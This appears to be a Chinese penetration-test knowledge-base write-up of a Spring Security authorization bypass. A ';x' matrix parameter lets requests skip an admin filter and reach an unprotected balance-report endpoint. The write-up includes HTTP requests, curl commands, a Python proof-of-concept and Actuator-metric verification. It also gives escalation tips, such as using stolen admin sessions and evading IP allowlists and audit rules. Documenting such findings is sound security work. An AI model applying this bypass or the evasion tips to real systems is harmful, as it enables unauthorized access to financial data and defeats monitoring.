# 管理端 GET /api;x/admin/balance-report 缺方法级 @PreAuthorize

> 机制层（为什么 `/api;x` 能跳过认证过滤器）见同靶 KB `spring-security-semicolon-matrix-param-first-segment-double`。
> 方法级鉴权的整体测绘模型见同靶 KB `spring-admin-percent-path-method-authz-gap-dto-leak`；本文是该模型下的又一个实例，并补上「逐请求 COUNT 归属」的定量判据。

## 一句话

Spring 管理端把授权写成逐个方法的 `@PreAuthorize` 而类上没有统一注解时，漏声明是必然的。`GET /api/admin/balance-report` 就是漏掉的那个：用 `/api;x/admin/balance-report` 越过 admin 认证过滤器后，未认证请求直接执行到控制器方法体，因空 `SecurityContext` 抛 NPE 返回 `500/50000`。

500 本身不可作为证据（很多路由映射前也回 500）。真正的判据是 **Actuator `http.server.requests` 的 `uri` 标签逐请求 COUNT 精确 +n/n 且不漂移**，加上该 pattern 的 `status` 标签历史包含 `200` —— 后者说明只要持任意管理员会话，canonical 路径就能直接读到余额报表。

## 前置条件

- 后端 Spring Boot + Spring MVC + Tomcat（WebFlux / Reactor Netty 行为不同，未验证）；
- 管理端认证是路径前缀过滤器，且已确认 `/api;x/admin/**` 可越过（基线 `/api/admin/**` → 401 `40110`）；
- 授权是方法级 `@PreAuthorize`，类上无统一注解；
- 客户端不做路径归一化：`python http.client` 或 `curl --path-as-is --noproxy '*'`。`requests` / `urllib3` 会把 `;x` 归一化掉，得到 401 假阴性；
- 无需任何 Cookie / Token / 账号；
- 目标 Actuator 未鉴权可读 `/actuator/metrics/http.server.requests`（做定量归属的必要条件）。

## 复现

### 0) canonical 基线：该路由受 admin 过滤器保护

```http
GET /api/admin/balance-report HTTP/1.1
Host: <TARGET>
Accept: application/json
```

```http
HTTP/1.1 401 Unauthorized
{"code":40110,"message":"auth required","data":null}
```

### 1) 正控：首段矩阵参数越过过滤器

```http
GET /api;x/admin/balance-report HTTP/1.1
Host: <TARGET>
Accept: application/json
X-Console-Request: browser-v2
```

```http
HTTP/1.1 500 Internal Server Error
{"code":50000,"message":"internal error","data":null}
```

`X-Console-Request: browser-v2` 是前端约定，非必需。同族 `/api;/admin/...`、`/api;x=1/admin/...` 等价。

### 2) 逐请求 COUNT 归属（核心判据）

`uri` 标签用 **canonical 模板名**，不是带 `;x` 的原始路径：

```bash
T=/<TARGET>
curl.exe -sS --noproxy '*' \
  "$T/actuator/metrics/http.server.requests?tag=uri:%2Fapi%2Fadmin%2Fbalance-report"
```

步骤：

1. 读一次，记 `measurements[COUNT]`；
2. 连发 3 次第 1 步请求；
3. 再读同一 tag：COUNT 应精确 +3；
4. 等 70s 再读：COUNT 不再变化（排除 micrometer step-registry 刷新延迟与迟到的伪计数）；
5. 看同一 tag 的 `availableTags`。

本次实测：

```
COUNT 7760.0 → 7763.0（+3/3），70s 后仍 7763.0
availableTags:
  exception = [NullPointerException, none]
  method    = [HEAD, GET]
  status    = [400, 500, 200]
```

判读：

- COUNT 逐请求 +n/n 且不漂移 ⇒ 请求确实匹配到该 MVC 模板、执行了方法体；
- `exception` 含 `NullPointerException` ⇒ 方法体里空 `SecurityContext` 取值炸了（handler 依赖身份但没做鉴权）；
- `status` 含 `200` ⇒ 该 pattern 历史成功过；持任意管理员会话时 canonical 路径即可返回数据。

最小复现脚本（保留原始路径，不做归一化）：

```python
import http.client, ssl, json

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def req(method, path, headers=None):
    c = http.client.HTTPSConnection("<TARGET>", 443, context=ctx, timeout=20)
    h = {"Accept": "application/json", "X-Console-Request": "browser-v2", "Connection": "close"}
    h.update(headers or {})
    c.request(method, path, headers=h)
    r = c.getresponse()
    body = r.read().decode(errors="replace")
    c.close()
    return r.status, body

def count():
    s, b = req("GET", "/actuator/metrics/http.server.requests?tag=uri:%2Fapi%2Fadmin%2Fbalance-report")
    return json.loads(b)["measurements"][0]["value"]

print("baseline canonical:", req("GET", "/api/admin/balance-report"))
print("matrix param     :", req("GET", "/api;x/admin/balance-report"))

before = count()
for _ in range(3):
    req("GET", "/api;x/admin/balance-report")
after = count()
print("COUNT", before, "->", after)   # 期望 +3
```

### 3) 阴性 / 阳性对照（防止把伪 500 当漏洞）

| 请求 | 状态 | COUNT 增量 | 判读 |
|---|---|---|---|
| `GET /api;x/admin/balance-report` | 500 `50000` | **+3 / 3** | 进 handler（本条成立） |
| `GET /api;x/admin/delivery/config` | 403 `40310` | +3 | 方法级 `@PreAuthorize` 拦在 handler 内 |
| `GET /api;x/admin/api-keys/1` | 500 | **+0** | 未映射方法的伪 500 |
| `GET /api;x/admin/delivery/config/preview` | 500 | **+0**（同期 `uri=UNKNOWN` +3） | 映射前拦截，落在 UNKNOWN 桶 |
| `OPTIONS /api;x/admin/balance-report` | 200, `Allow: GET,HEAD,OPTIONS` | — | 路由形态确认 |
| `OPTIONS /api/admin/balance-report` | 401 `40110` | — | 过滤器只认 canonical 前缀 |

**只有「500 + COUNT 精确 +n + 无 UNKNOWN 分流」才算进入 handler。** 这一条是把「真的缺授权」与「映射前失败的伪 500」区分开的唯一可靠办法。

### 4) 未认证参数面（拿不到数据）

按前端 chunk 契约试 `page / size / date / q / excludeMultisig / recovered`：无参、`page=0&size=50`、`page=abc`、`size=abc`、`appId=<uuid>` 等 10 组均 `500/50000`；仅 `Accept: text/html` + `page=abc` 返回 400 Whitelabel。证明参数绑定在 handler 层执行，但仍因空 `SecurityContext` 失败。

## 状态码 / 指标分档表

| 现象 | 含义 | 价值 |
|---|---|---|
| 401 `40110` | admin 认证过滤器命中 | `;x` 绕过不成立 |
| 403 `40310` + COUNT +n | 进 handler，方法级 `@PreAuthorize` 拦截 | 该 handler 有授权 |
| 500 `50000` + COUNT **+n/n** | 进 handler，空 SecurityContext NPE | 强证据：方法级授权缺失 |
| 500 + COUNT **+0** | 映射前失败 / 未映射伪 500（可能计入 UNKNOWN） | 不算漏洞 |
| 200 + 真实数据 | 完全未授权 | 直接升级 high/critical |
| status 标签含 200 | 该 pattern 历史成功 | 持任意管理员会话即可利用 |

## 定性边界

- 本次零凭据未取得业务数据：500 来自空 `SecurityContext` NPE；
- 单点漏洞为 broken-access-control **low**；
- **但** `status` 标签含 `200` 是关键升级信号：一旦从别处取得任意管理员会话（弱口令 / JWT 弱密钥 / 前端 bundle 或 heapdump 里的 token），canonical `GET /api/admin/balance-report` 直接返回余额报表，此时应升级为数据泄露；
- 持会话后再用 `;x` 前缀，可绕开额外挂在 `/api/admin` 上的 IP 白名单 / 频控 / 审计规则。

## 失败时的常见原因

1. **客户端归一化**：`requests` / `urllib3` 把 `/api;x` 变成 `/api` → 恒 401；`curl` 不加 `--path-as-is` 同样。用 `http.client` 并打印实际 request line 核对。
2. **前置层归一化**：nginx `merge_slashes` / CDN URI normalize 在 Tomcat 之前改写或拒绝分号 → 连 `;x` 也 401。
3. **Actuator tag 写错**：`uri` 标签值必须 URL 编码（`%2Fapi%2Fadmin%2Fbalance-report`），且是 canonical 模板名；带 `;x` 的原始路径不会出现在该标签里。
4. **指标没刷新就下结论**：必须「读 → 发 → 等 ≥1.5s → 再读」，并用 70s 后复读排除 step-registry 延迟；同时检查 `uri=UNKNOWN` 计数是否被分流。
5. **只看 500 就认定进 handler**：必须 COUNT +n 且 UNKNOWN 不增，否则可能是 `config/preview` 型映射前拦截。
6. **把 403 当失败**：`40310` 恰好证明进控制器且方法级鉴权有效，是本文的对照组，不是漏洞点。
7. **用 `;x` 打 canonical 401 当结论**：401 只说明过滤器在，不能说明 handler 有没有授权，必须继续走到 500/403/400 才有信息。

## 证伪条件

若 `GET /api;x/admin/balance-report` 在 Actuator 对应 uri pattern 上的 COUNT 不增（像 `api-keys/{id}` 那样 +0），或增量为 0 且 `uri=UNKNOWN` 同步增加，则请求未进入 handler，本条不成立。本次实测 +3/3 且 70s 后不复变，故成立。